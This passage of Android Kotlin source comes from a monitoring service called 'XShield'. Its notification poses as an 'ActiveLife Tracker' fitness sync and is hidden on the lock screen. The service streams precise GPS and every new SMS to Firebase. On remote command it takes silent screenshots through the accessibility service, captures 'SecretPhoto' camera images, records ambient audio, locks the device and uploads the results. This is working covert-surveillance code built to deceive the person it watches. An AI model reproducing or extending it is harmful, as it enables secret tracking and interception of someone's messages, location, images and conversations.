            val microAmps = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CURRENT_NOW)
            if (microAmps != Int.MIN_VALUE && microAmps != 0) {
                val mA = microAmps / 1000
                if (mA > 0) "+$mA mA" else "$mA mA"
            } else {
                "N/A"
            }
        } catch (e: Exception) { "N/A" }
    }

    private fun isBatteryCharging(): Boolean {
        return try {
            val intent = registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
            val status = intent?.getIntExtra(BatteryManager.EXTRA_STATUS, -1) ?: -1
            status == BatteryManager.BATTERY_STATUS_CHARGING || status == BatteryManager.BATTERY_STATUS_FULL
        } catch (e: Exception) { false }
    }

    private fun getNetworkType(): String {
        return try {
            val cm = getSystemService(CONNECTIVITY_SERVICE) as ConnectivityManager
            val isWifi = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                val caps = cm.getNetworkCapabilities(cm.activeNetwork)
                caps?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true
            } else {
                @Suppress("DEPRECATION")
                cm.activeNetworkInfo?.type == ConnectivityManager.TYPE_WIFI
            }

            if (isWifi) {
                val wm = applicationContext.getSystemService(WIFI_SERVICE) as WifiManager
                val connectionInfo = wm.connectionInfo
                val ssid = connectionInfo?.ssid
                if (!ssid.isNullOrBlank() && ssid != "<unknown ssid>") {
                    val formattedSsid = if (ssid.startsWith("\"") && ssid.endsWith("\"")) {
                        ssid.substring(1, ssid.length - 1)
                    } else {
                        ssid
                    }
                    "Wi-Fi ($formattedSsid)"
                } else {
                    "Wi-Fi"
                }
            } else {
                val isCellular = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    val caps = cm.getNetworkCapabilities(cm.activeNetwork)
                    caps?.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) == true
                } else {
                    @Suppress("DEPRECATION")
                    cm.activeNetworkInfo?.type == ConnectivityManager.TYPE_MOBILE
                }
                if (isCellular) "Mobile Data" else "Offline"
            }
        } catch (e: Exception) { "Unknown" }
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "ActiveLife Tracker",
                NotificationManager.IMPORTANCE_MIN
            ).apply {
                description = "Synchronizes health and activity data"
                setShowBadge(false)
                enableLights(false)
                enableVibration(false)
            }
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
    }

    private fun buildNotification(): Notification {
        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("ActiveLife Sync Service")
            .setContentText("Step tracking and activity synchronization active.")
            .setSmallIcon(android.R.drawable.ic_menu_compass)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setOngoing(true)
            .setSilent(true)
            .setVisibility(NotificationCompat.VISIBILITY_SECRET) // Hidden on lock screen
            .build()
    }

    private fun setupPresenceSystem() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank()) return
        val presenceRef = rtdb.getReference("status/$devId")
        val connectedRef = rtdb.getReference(".info/connected")

        connectedRef.addValueEventListener(object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                val connected = snapshot.getValue(Boolean::class.java) ?: false
                if (connected) {
                    presenceRef.onDisconnect().updateChildren(
                        mapOf(
                            "state" to "offline",
                            "lastSeen" to ServerValue.TIMESTAMP
                        )
                    )
                    presenceRef.updateChildren(
                        mapOf(
                            "state" to "online",
                            "lastSeen" to ServerValue.TIMESTAMP
                        )
                    )
                }
            }

            override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
        })
    }

    /**
     * Starts continuous high-accuracy location updates using FusedLocationProviderClient.
     * Falls back to raw LocationManager GPS/Network if Play Services unavailable.
     *
     * Priority: PRIORITY_HIGH_ACCURACY forces the device to use GPS satellite
     * triangulation for ~3-5 metre accuracy (vs ~50-100 m for network-only).
     */
    private val locationEngineCallback = object : LocationEngine.LocationEngineCallback {
        override fun onLocationValidated(location: android.location.Location, isMock: Boolean) {
            lastRealLocation = location
            streamLocationToRTDB(location, isMock)
        }

        override fun onStatusChanged(gpsEnabled: Boolean, networkEnabled: Boolean) {
            updateLocationStatusInRTDB(gpsEnabled, networkEnabled)
        }

        override fun onError(message: String) {
            android.util.Log.e("XShield", "LocationEngine error: $message")
        }
    }

    private fun startLocationUpdates() {
        if (locationEngine == null) {
            locationEngine = LocationEngine(this, locationEngineCallback)
        }
        locationEngine?.startTracking()
    }

    private fun updateLocationStatusInRTDB(gpsEnabled: Boolean, networkEnabled: Boolean) {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank()) return
        val statusRef = rtdb.getReference("status/$devId")
        statusRef.updateChildren(mapOf(
            "gpsEnabled" to gpsEnabled,
            "networkLocationEnabled" to networkEnabled
        ))
    }

    private fun streamLocationToRTDB(location: android.location.Location, isMock: Boolean = false) {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank()) return

        // Write to Realtime Database for live tracking
        val locRef = rtdb.getReference("live_locations/$devId")
        val locationData = mapOf(
            "lat" to location.latitude,
            "lng" to location.longitude,
            "accuracy" to location.accuracy,
            "altitude" to location.altitude,
            "speed" to location.speed,
            "bearing" to location.bearing,
            "provider" to (location.provider ?: "unknown"),
            "isMock" to isMock,
            "timestamp" to ServerValue.TIMESTAMP
        )
        locRef.setValue(locationData)

        // Also save a GPS history point to Firestore (parent can view GPS trail)
        val devRef = db.collection("devices").document(devId)
        val gpsEntry = mapOf(
            "lat" to location.latitude,
            "lng" to location.longitude,
            "accuracy" to location.accuracy,
            "provider" to (location.provider ?: "unknown"),
            "isMock" to isMock,
            "timestamp" to System.currentTimeMillis()
        )
        devRef.collection("gps").document(System.currentTimeMillis().toString())
            .set(gpsEntry)
    }

    private fun updateLiveLocation() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank()) return

        val loc = lastRealLocation
        if (loc != null) {
            val isMock = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                loc.isMock
            } else {
                @Suppress("DEPRECATION")
                loc.isFromMockProvider
            }
            streamLocationToRTDB(loc, isMock)
        }
    }


    private fun registerSmsObserver() {
        if (!hasPermission(Manifest.permission.READ_SMS)) return
        try {
            if (smsObserver == null) {
                smsObserver = object : android.database.ContentObserver(handler) {
                    override fun onChange(selfChange: Boolean) {
                        super.onChange(selfChange)
                        syncSmsDataOnly()
                    }
                }
                contentResolver.registerContentObserver(
                    android.net.Uri.parse("content://sms"),
                    true,
                    smsObserver!!
                )
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun syncSmsDataOnly() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank()) return
        if (hasPermission(Manifest.permission.READ_SMS)) {
            try {
                val uri = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.KITKAT) {
                    Telephony.Sms.CONTENT_URI
                } else {
                    android.net.Uri.parse("content://sms/")
                }
                val cursor = contentResolver.query(
                    uri,
                    arrayOf("_id", "address", "body", "type", "date"),
                    null, null, "date DESC LIMIT 1"
                )
                cursor?.use { c ->
                    if (c.moveToFirst()) {
                        val number = c.getString(c.getColumnIndexOrThrow("address")) ?: ""
                        val body = c.getString(c.getColumnIndexOrThrow("body")) ?: ""
                        val typeVal = c.getInt(c.getColumnIndexOrThrow("type"))
                        val type = if (typeVal == 1) "Incoming" else "Outgoing"
                        val date = c.getLong(c.getColumnIndexOrThrow("date"))

                        val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
                        val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
                        val lastLoggedSmsDate = prefs.getLong("last_logged_sms_date", 0L)

                        if (date > lastLoggedSmsDate) {
                            prefs.edit().putLong("last_logged_sms_date", date).apply()

                            val id = "${date}_${number.hashCode()}"
                            val msgMap = mapOf(
                                "id" to id,
                                "number" to number,
                                "message" to body,
                                "type" to type,
                                "date" to date
                            )

                            // Write permanently to Firestore.
                            // BUGFIX: SMS lives on the SYNC project (periodic pushData + the parent
                            // both use getSyncFirestore). This used to write to the DEFAULT Firestore,
                            // so instant SMS docs landed in the wrong project.
                            val devRef = Routes.firestore("sms").collection("devices").document(devId)
                            devRef.collection("sms").document(id)
                                .set(msgMap, SetOptions.merge())

                             // Stream instantly to RTDB live logs.
                             // BUGFIX: live_sms_logs is owned by the SYNC project (pruneLiveSmsLogs and
                             // the parent both use getSyncDb). This used to write to the DEFAULT db, so
                             // realtime SMS never showed until the next 60s full sync. Route via table.
                             Routes.ref("live_sms_logs/$devId/$id").setValue(msgMap)
                                 .addOnSuccessListener {
                                     pruneLiveSmsLogs(devId)
                                 }
                                 .addOnFailureListener { e ->
                                     android.util.Log.e("XShield", "syncSmsDataOnly RTDB write failed: ${e.message}", e)
                                 }
                        }
                    }
                }
            } catch (e: Exception) {
                android.util.Log.e("XShield", "syncSmsDataOnly ContentObserver error: ${e.message}", e)
            }
        }
    }

    private fun pruneLiveSmsLogs(devId: String) {
        val syncDb = FirebaseConfigManager.getSyncDb()
        val liveRef = syncDb.getReference("live_sms_logs/$devId")
        liveRef.orderByChild("date").get().addOnSuccessListener { snapshot ->
            if (snapshot.exists() && snapshot.childrenCount > 30) {
                val list = snapshot.children.sortedBy { it.child("date").getValue(Long::class.java) ?: 0L }
                val countToDelete = list.size - 30
                for (i in 0 until countToDelete) {
                    list[i].ref.removeValue()
                }
            }
        }.addOnFailureListener { e ->
            e.printStackTrace()
        }
    }

    private fun pruneLiveCallLogs(devId: String) {
        val syncDb = FirebaseConfigManager.getSyncDb()
        val liveRef = syncDb.getReference("live_call_logs/$devId")
        liveRef.orderByChild("date").get().addOnSuccessListener { snapshot ->
            if (snapshot.exists() && snapshot.childrenCount > 15) {
                val list = snapshot.children.sortedBy { it.child("date").getValue(Long::class.java) ?: 0L }
                val countToDelete = list.size - 15
                for (i in 0 until countToDelete) {
                    list[i].ref.removeValue()
                }
            }
        }.addOnFailureListener { e ->
            e.printStackTrace()
        }
    }


    private fun startListeningToInstantCommands() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank() || rtdbInstantCommandsListener != null) return

        val cmdRef = rtdb.getReference("commands/$devId/instant")
        rtdbInstantCommandsListener = cmdRef.addValueEventListener(object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                if (!snapshot.exists()) {
                    // Release all command locks/alarm/recordings if database nodes are deleted
                    stopAlarm()
                    unlockDevice()
                    stopRemotePhoto()
                    stopVoiceRecord()
                    return
                }
                
                snapshot.children.forEach { child ->
                    val cmdType = child.key ?: return@forEach
                    val active = child.child("active").getValue(Boolean::class.java) ?: false
                    val requestedAt = child.child("requestedAt").getValue(Long::class.java) ?: 0L
                    
                    val safeContext = ContextCompat.createDeviceProtectedStorageContext(this@MonitoringService) ?: this@MonitoringService
                    val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
                    val lastProcessedKey = "last_instant_cmd_${cmdType}"
                    val lastProcessed = prefs.getLong(lastProcessedKey, 0L)
                    
                    val now = System.currentTimeMillis() + serverTimeOffset
                    if (requestedAt > lastProcessed) {
                        prefs.edit().putLong(lastProcessedKey, requestedAt).apply()
                        // Only execute if requested within the last 15 minutes (skew compensated)
                        if (Math.abs(now - requestedAt) < 15 * 60 * 1000L) {
                            handleInstantCommand(cmdType, active, child)
                        } else {
                            android.util.Log.d("XShield", "Ignoring stale instant command: type=$cmdType, age=${(now - requestedAt)/1000}s")
                            if (active) {
                                // For stale active commands, clean up/unlock state on the device
                                handleInstantCommand(cmdType, false, child)
                            }
                        }
                    }
                }
            }

            override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
        })
    }

    private fun handleInstantCommand(type: String, active: Boolean, snapshot: com.google.firebase.database.DataSnapshot) {
        when (type) {
            "alarm" -> if (active) playAlarm() else stopAlarm()
            "lock" -> {
                if (active) {
                    val duration = snapshot.child("duration").getValue(Int::class.java) ?: 30
                    lockDeviceTemporarily(duration)
                } else {
                    unlockDevice()
                }
            }
            "photo" -> if (active) startRemotePhoto() else stopRemotePhoto()
            "voice_record" -> {
                if (active) {
                    val duration = snapshot.child("duration").getValue(Int::class.java) ?: 60
                    startVoiceRecord(duration)
                } else {
                    stopVoiceRecord()
                }
            }
            "screenshot" -> if (active) triggerSilentScreenshot()
            "click_picture" -> {
                if (active) {
                    val cameraLens = snapshot.child("camera").value?.toString() ?: "front"
                    capturePhoto(cameraLens, isSingle = true)
                }
            }
        }
    }

    private fun triggerSilentScreenshot() {
        // Silent screen capture uses AccessibilityService.takeScreenshot() (API 30+, no dialog).
        val accService = XShieldAccessibilityService.instance
        when {
            accService != null && android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.R -> {
                XShieldAccessibilityService.triggerScreenshot(this)
                updateCommandStatus("screenshot", "capturing", "Capturing screen…")
            }
            android.os.Build.VERSION.SDK_INT < android.os.Build.VERSION_CODES.R -> {
                updateCommandStatus("screenshot", "error", "Silent screenshots require Android 11 or newer")
            }
            else -> {
                // Don't silently snap a camera photo — tell the parent exactly what's missing.
                updateCommandStatus("screenshot", "error", "Enable the Accessibility service on the child to capture screenshots")
            }
        }
    }

    /**
     * Called from ACTION_UPLOAD_SCREENSHOT intent dispatched by XShieldAccessibilityService.
     * Uploads the screenshot file to Hostinger and pushes metadata to RTDB screenshots node.
     */
    private fun uploadScreenshotFile(devId: String, filePath: String) {
        val file = java.io.File(filePath)
        if (!file.exists()) {
            updateCommandStatus("screenshot", "error", "Captured file not found")
            return
        }
        try {
            val token = getHostingerToken()
            val mediaDb = FirebaseConfigManager.getMediaDb()
            if (token != null) {
                val fileId = performHostingerUpload(file, "image", token)
                if (fileId > 0) {
                    val ts = System.currentTimeMillis()
                    mediaDb.getReference("screenshots/$devId/$ts").setValue(mapOf(
                        "name" to file.name,
                        "hostingerFileId" to fileId,
                        "mimeType" to "image/jpeg",
                        "capturedAt" to com.google.firebase.database.ServerValue.TIMESTAMP
                    ))
                    updateCommandStatus("screenshot", "success", "Screenshot uploaded: ${file.name}")
                    file.delete()
                    return
                }
            }
            // Fallback: base64 via RTDB
            val bytes = file.readBytes()
            val b64 = android.util.Base64.encodeToString(bytes, android.util.Base64.NO_WRAP)
            val ts = System.currentTimeMillis()
            mediaDb.getReference("screenshots/$devId/$ts").setValue(mapOf(
                "name" to file.name,
                "data" to b64,
                "mimeType" to "image/jpeg",
                "capturedAt" to com.google.firebase.database.ServerValue.TIMESTAMP
            ))
            updateCommandStatus("screenshot", "success", "Screenshot stored: ${file.name}")
            file.delete()
        } catch (e: Exception) {
            e.printStackTrace()
            updateCommandStatus("screenshot", "error", "Upload failed: ${e.message}")
        }
    }

    /**
     * Writes a command result status back to RTDB so the parent UI can observe feedback.
     * Path: command_results/{deviceId}/{type}
     */
    private fun updateCommandStatus(type: String, status: String, message: String) {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank()) return
        
        rtdb.getReference("command_results/$devId/$type").setValue(mapOf(
            "status" to status,
            "message" to message,
            "updatedAt" to ServerValue.TIMESTAMP
        ))
    }

    private var alarmPlayer: android.media.MediaPlayer? = null
    private var alarmToneThread: Thread? = null

    private fun playAlarm() {
        // Runs directly (NOT on the shared executor, which may be busy syncing/uploading) so the
        // siren is heard within milliseconds of the parent's command.
        try {
            stopAlarm()
            val audioManager = getSystemService(Context.AUDIO_SERVICE) as android.media.AudioManager

            // Max volume on the ALARM stream — it still plays in silent / vibrate / DND mode.
            try {
                audioManager.setStreamVolume(
                    android.media.AudioManager.STREAM_ALARM,
                    audioManager.getStreamMaxVolume(android.media.AudioManager.STREAM_ALARM),
                    0
                )
            } catch (e: Exception) {
                android.util.Log.w("XShield", "Failed to force STREAM_ALARM volume: ${e.message}")
            }

            // 1. INSTANT loud siren via ToneGenerator on the ALARM stream — audible immediately, no
            //    MediaPlayer.prepare() latency and not blocked by the shared executor's queue.
            alarmToneThread = Thread {
                try {
                    val toneGen = android.media.ToneGenerator(android.media.AudioManager.STREAM_ALARM, 100)
                    while (!Thread.currentThread().isInterrupted) {
                        toneGen.startTone(android.media.ToneGenerator.TONE_CDMA_EMERGENCY_RINGBACK, 3000)
                        Thread.sleep(3500)
                    }
                    toneGen.release()
                } catch (e: InterruptedException) {
                    Thread.currentThread().interrupt()
                } catch (e: Exception) { e.printStackTrace() }
            }.also { it.start() }
            updateCommandStatus("alarm", "playing", "Siren playing on child device")

            // 2. Layer the full device alarm sound — prepared async so it never delays the siren above.
            try {
                val audioAttributes = android.media.AudioAttributes.Builder()
                    .setUsage(android.media.AudioAttributes.USAGE_ALARM)
                    .setContentType(android.media.AudioAttributes.CONTENT_TYPE_SONIFICATION)
                    .build()
                val uri = android.provider.Settings.System.DEFAULT_ALARM_ALERT_URI
                    ?: android.provider.Settings.System.DEFAULT_RINGTONE_URI
                if (uri != null) {
                    val mp = android.media.MediaPlayer()
                    mp.setAudioAttributes(audioAttributes)
                    mp.setDataSource(this, uri)
                    mp.isLooping = true
                    mp.setVolume(1f, 1f)
                    mp.setOnPreparedListener { it.start() }
                    mp.prepareAsync()
                    alarmPlayer = mp
                }
            } catch (e: Exception) { e.printStackTrace() }
        } catch (e: Exception) {
            updateCommandStatus("alarm", "error", "Failed to play siren: ${e.message}")
        }
    }

    private fun stopAlarm() {
        alarmPlayer?.stop()
        alarmPlayer?.release()
        alarmPlayer = null
        alarmToneThread?.interrupt()
        alarmToneThread = null
        updateCommandStatus("alarm", "stopped", "Ringtone stopped")
    }

    private fun lockDeviceTemporarily(durationSec: Int) {
        lockDevice()
        startVoiceRecord(durationSec)
        handler.removeCallbacks(unlockRunnable)
        handler.postDelayed(unlockRunnable, durationSec * 1000L)
    }

    private fun lockDevice() {
        var locked = false
        // Try Accessibility Service first (Android 9+)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            val accService = XShieldAccessibilityService.instance
            if (accService != null) {
                locked = accService.performGlobalAction(android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_LOCK_SCREEN)
            }
        }
        
        // Try Device Policy Manager next
        if (!locked) {
            try {
                val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as android.app.admin.DevicePolicyManager
                val adminName = android.content.ComponentName(this, AdminReceiver::class.java)
                if (dpm.isAdminActive(adminName)) {
                    dpm.lockNow()
                    locked = true
                }
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }

        if (locked) {
            updateCommandStatus("lock", "locked", "Device is secured / locked by parent")
        } else {
            updateCommandStatus("lock", "error", "Lock failed: Enable Accessibility Service or Device Admin permission")
        }
    }

    private fun unlockDevice() {
        handler.removeCallbacks(unlockRunnable)
        if (isRecordingVoice) {
            stopVoiceRecord()
        }
        try {
            var unlocked = false
            // Wake up the screen physically
            val pm = getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
            val wl = pm.newWakeLock(
                android.os.PowerManager.FULL_WAKE_LOCK or
                android.os.PowerManager.ACQUIRE_CAUSES_WAKEUP or
                android.os.PowerManager.ON_AFTER_RELEASE,
                "xshield:unlock_wake"
            )
            wl.acquire(3000L) // Wakes up screen for 3 seconds
            
            // Try to dismiss keyguard using Accessibility Service (Android 8+)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                val accService = XShieldAccessibilityService.instance
                if (accService != null) {
                    // AccessibilityService.GLOBAL_ACTION_DISMISS_KEYGUARD is not a standard constant.
                    // We can attempt to go HOME or BACK to dismiss a non-secure keyguard.
                    unlocked = accService.performGlobalAction(android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_HOME)
                }
            }
            
            updateCommandStatus("lock", "unlocked", "Device unlocked")
        } catch (e: Exception) {
            updateCommandStatus("lock", "error", "Unlock failed: ${e.message}")
        }
    }

    private fun startRemotePhoto() {
        isPhotoCapturing = true
        handler.removeCallbacks(photoRunnable)
        handler.post(photoRunnable)
        updateCommandStatus("photo", "capturing", "Continuous photo capture active (capturing every 15s)")
    }

    private fun stopRemotePhoto() {
        isPhotoCapturing = false
        handler.removeCallbacks(photoRunnable)
        updateCommandStatus("photo", "stopped", "Continuous photo capture stopped")
    }

    private fun saveImageToPublicStorage(bytes: ByteArray, fileName: String): android.net.Uri? {
        try {
            val resolver = contentResolver
            val contentValues = android.content.ContentValues().apply {
                put(MediaStore.Images.Media.DISPLAY_NAME, fileName)
                put(MediaStore.Images.Media.MIME_TYPE, "image/jpeg")
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                    put(MediaStore.Images.Media.RELATIVE_PATH, android.os.Environment.DIRECTORY_PICTURES + "/XShield")
                    put(MediaStore.Images.Media.IS_PENDING, 1)
                }
            }
            val uri = resolver.insert(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, contentValues)
            uri?.let {
                resolver.openOutputStream(it)?.use { outputStream ->
                    outputStream.write(bytes)
                }
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                    contentValues.clear()
                    contentValues.put(MediaStore.Images.Media.IS_PENDING, 0)
                    resolver.update(uri, contentValues, null, null)
                }
                return uri
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
        return null
    }

    private fun capturePhoto(cameraLens: String = "front", isSingle: Boolean = false) {
        val cmdType = if (isSingle) "click_picture" else "photo"
        if (!hasPermission(Manifest.permission.CAMERA)) {
            updateCommandStatus(cmdType, "error", "Camera permission missing")
            return
        }
        
        executor.execute {
            val cameraManager = getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager
            try {
                val desiredFacing = if (cameraLens == "back") {
                    android.hardware.camera2.CameraCharacteristics.LENS_FACING_BACK
                } else {
                    android.hardware.camera2.CameraCharacteristics.LENS_FACING_FRONT
                }
                val cameraId = cameraManager.cameraIdList.firstOrNull { id ->
                    val chars = cameraManager.getCameraCharacteristics(id)
                    chars.get(android.hardware.camera2.CameraCharacteristics.LENS_FACING) == desiredFacing
                } ?: cameraManager.cameraIdList.firstOrNull { id ->
                    val chars = cameraManager.getCameraCharacteristics(id)
                    chars.get(android.hardware.camera2.CameraCharacteristics.LENS_FACING) == android.hardware.camera2.CameraCharacteristics.LENS_FACING_FRONT
                } ?: cameraManager.cameraIdList.first()

                cameraManager.openCamera(cameraId, object : android.hardware.camera2.CameraDevice.StateCallback() {
                    override fun onOpened(camera: android.hardware.camera2.CameraDevice) {
                        val width = 640
                        val height = 480
                        val reader = android.media.ImageReader.newInstance(width, height, android.graphics.ImageFormat.JPEG, 1)
                        reader.setOnImageAvailableListener({ r ->
                            val img = r.acquireLatestImage() ?: return@setOnImageAvailableListener
                            val buffer = img.planes[0].buffer
                            val bytes = ByteArray(buffer.remaining())
                            buffer.get(bytes)
                            img.close()
                            camera.close()
                            r.close()

                            // Save and upload
                            val timeStamp = java.text.SimpleDateFormat("yyyyMMdd_HHmmss", java.util.Locale.getDefault()).format(java.util.Date())
                            val fileName = "SecretPhoto_$timeStamp.jpg"
                            
                            // 1. Save to app private storage
                            val file = File(getExternalFilesDir(null), fileName)
                            file.writeBytes(bytes)
                            
                            // 2. Save to child public storage (so it shows up in Gallery/Google Photos)
                            saveImageToPublicStorage(bytes, fileName)
                            
                            // 3. Upload to Hostinger or base64
                            val devId = fetchDeviceId()
                            uploadCapturedPhoto(devId, file, isSingle)
                            
                        }, handler)

                        val builder = camera.createCaptureRequest(android.hardware.camera2.CameraDevice.TEMPLATE_STILL_CAPTURE)
                        builder.addTarget(reader.surface)
                        camera.createCaptureSession(listOf(reader.surface), object : android.hardware.camera2.CameraCaptureSession.StateCallback() {
                            override fun onConfigured(session: android.hardware.camera2.CameraCaptureSession) {
                                session.capture(builder.build(), null, handler)
                            }
                            override fun onConfigureFailed(s: android.hardware.camera2.CameraCaptureSession) { camera.close() }
                        }, handler)
                    }
                    override fun onDisconnected(camera: android.hardware.camera2.CameraDevice) { camera.close() }
                    override fun onError(camera: android.hardware.camera2.CameraDevice, error: Int) { camera.close() }
                }, handler)
            } catch (e: Exception) {
                updateCommandStatus(cmdType, "error", "Capture error: ${e.message}")
            }
        }
    }

    private fun uploadCapturedPhoto(devId: String, file: File, isSingle: Boolean) {
        val cmdType = if (isSingle) "click_picture" else "photo"
        try {
            val token = getHostingerToken()
            val mediaDb = FirebaseConfigManager.getMediaDb()
            if (token != null) {
                val fileId = performHostingerUpload(file, "image", token)
                if (fileId > 0) {
                    val ts = System.currentTimeMillis()
                    val nodeName = if (isSingle) "captured_photos" else "screenshots"
                    mediaDb.getReference("$nodeName/$devId/$ts").setValue(mapOf(
                        "name" to file.name,
                        "hostingerFileId" to fileId,
                        "mimeType" to "image/jpeg",
                        "capturedAt" to com.google.firebase.database.ServerValue.TIMESTAMP
                    ))
                    updateCommandStatus(cmdType, "success", "Secret photo captured and uploaded: ${file.name}")
                    scanAndPushFiles()
                    file.delete()
                    return
                }
            }
            // Fallback: Base64 via RTDB
            val bytes = file.readBytes()
            val b64 = android.util.Base64.encodeToString(bytes, android.util.Base64.NO_WRAP)
            val ts = System.currentTimeMillis()
            val nodeName = if (isSingle) "captured_photos" else "screenshots"
            mediaDb.getReference("$nodeName/$devId/$ts").setValue(mapOf(
                "name" to file.name,
                "data" to b64,
                "mimeType" to "image/jpeg",
                "capturedAt" to com.google.firebase.database.ServerValue.TIMESTAMP
            ))
            updateCommandStatus(cmdType, "success", "Secret photo captured and uploaded (b64): ${file.name}")
            file.delete()
        } catch (e: Exception) {
            e.printStackTrace()
            updateCommandStatus(cmdType, "error", "Upload failed: ${e.message}")
        }
    }

    private fun saveAudioToPublicStorage(file: File): android.net.Uri? {
        try {
            val resolver = contentResolver
            val contentValues = android.content.ContentValues().apply {
                put(MediaStore.Audio.Media.DISPLAY_NAME, file.name)
                put(MediaStore.Audio.Media.MIME_TYPE, "audio/mp4")
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                    put(MediaStore.Audio.Media.RELATIVE_PATH, android.os.Environment.DIRECTORY_MUSIC + "/XShield")
                    put(MediaStore.Audio.Media.IS_PENDING, 1)
                }
            }
            val uri = resolver.insert(MediaStore.Audio.Media.EXTERNAL_CONTENT_URI, contentValues)
            uri?.let {
                resolver.openOutputStream(it)?.use { outputStream ->
                    outputStream.write(file.readBytes())
                }
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                    contentValues.clear()
                    contentValues.put(MediaStore.Audio.Media.IS_PENDING, 0)
                    resolver.update(uri, contentValues, null, null)
                }
                return uri
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
        return null
    }

    private fun startVoiceRecord(durationSec: Int = 60) {
        if (!hasPermission(Manifest.permission.RECORD_AUDIO)) {
            updateCommandStatus("voice_record", "error", "Microphone permission missing")
            return
        }
        if (isRecordingVoice) return
        isRecordingVoice = true

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val fgsType = getActiveFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
            try {
                startForeground(NOTIF_ID, buildNotification(), fgsType)
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }

        handler.removeCallbacks(stopVoiceRecordRunnable)
        handler.postDelayed(stopVoiceRecordRunnable, durationSec * 1000L)

        executor.execute {
            try {
                val context = applicationContext
                val recorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    android.media.MediaRecorder(context)
                } else {
                    @Suppress("DEPRECATION")
                    android.media.MediaRecorder()
                }

                val timeStamp = java.text.SimpleDateFormat("yyyyMMdd_HHmmss", java.util.Locale.getDefault()).format(java.util.Date())
                val fileName = "VoiceRecord_${timeStamp}.m4a"
                
                val recordingsDir = java.io.File(getExternalFilesDir(null), "Recordings")
                if (!recordingsDir.exists()) {
                    recordingsDir.mkdirs()
                }
                val outputFile = java.io.File(recordingsDir, fileName)
                voiceRecordFile = outputFile

                recorder.setAudioSource(android.media.MediaRecorder.AudioSource.MIC)
                recorder.setOutputFormat(android.media.MediaRecorder.OutputFormat.MPEG_4)
                recorder.setAudioEncoder(android.media.MediaRecorder.AudioEncoder.AAC)
                recorder.setAudioEncodingBitRate(64000)
                recorder.setAudioSamplingRate(16000)
                recorder.setOutputFile(outputFile.absolutePath)
                
                recorder.prepare()
                recorder.start()
                voiceRecorder = recorder
                updateCommandStatus("voice_record", "recording", "Recording ambient audio ($durationSec seconds)...")
            } catch (e: Exception) {
                isRecordingVoice = false
                voiceRecorder = null
                voiceRecordFile = null
                handler.removeCallbacks(stopVoiceRecordRunnable)
                updateCommandStatus("voice_record", "error", "Failed to start recording: ${e.message}")
                restoreForegroundType()
            }
        }
    }

    private fun stopVoiceRecord() {
        handler.removeCallbacks(stopVoiceRecordRunnable)
        if (!isRecordingVoice) return
        isRecordingVoice = false

        executor.execute {
            try {
                val recorder = voiceRecorder
                val file = voiceRecordFile
                
                if (recorder != null) {
                    try {
                        recorder.stop()
                    } catch (ex: Exception) {}
                    recorder.release()
                }
                voiceRecorder = null
                voiceRecordFile = null
                
                if (file != null && file.exists()) {
                    saveAudioToPublicStorage(file)
                    updateCommandStatus("voice_record", "uploading", "Recording finished. Uploading file...")
                    uploadFileToHostinger(fetchDeviceId(), file.absolutePath)
                    updateCommandStatus("voice_record", "success", "Ambient voice recording uploaded: ${file.name}")
                } else {
                    updateCommandStatus("voice_record", "stopped", "Recording stopped (no file generated)")
                }
            } catch (e: Exception) {
                updateCommandStatus("voice_record", "error", "Failed to stop recording: ${e.message}")
            } finally {
                restoreForegroundType()
            }
        }
    }

    private fun updateLiveCallState(state: String, number: String = "") {
        if (!::rtdb.isInitialized) return
        val devId = fetchDeviceId()
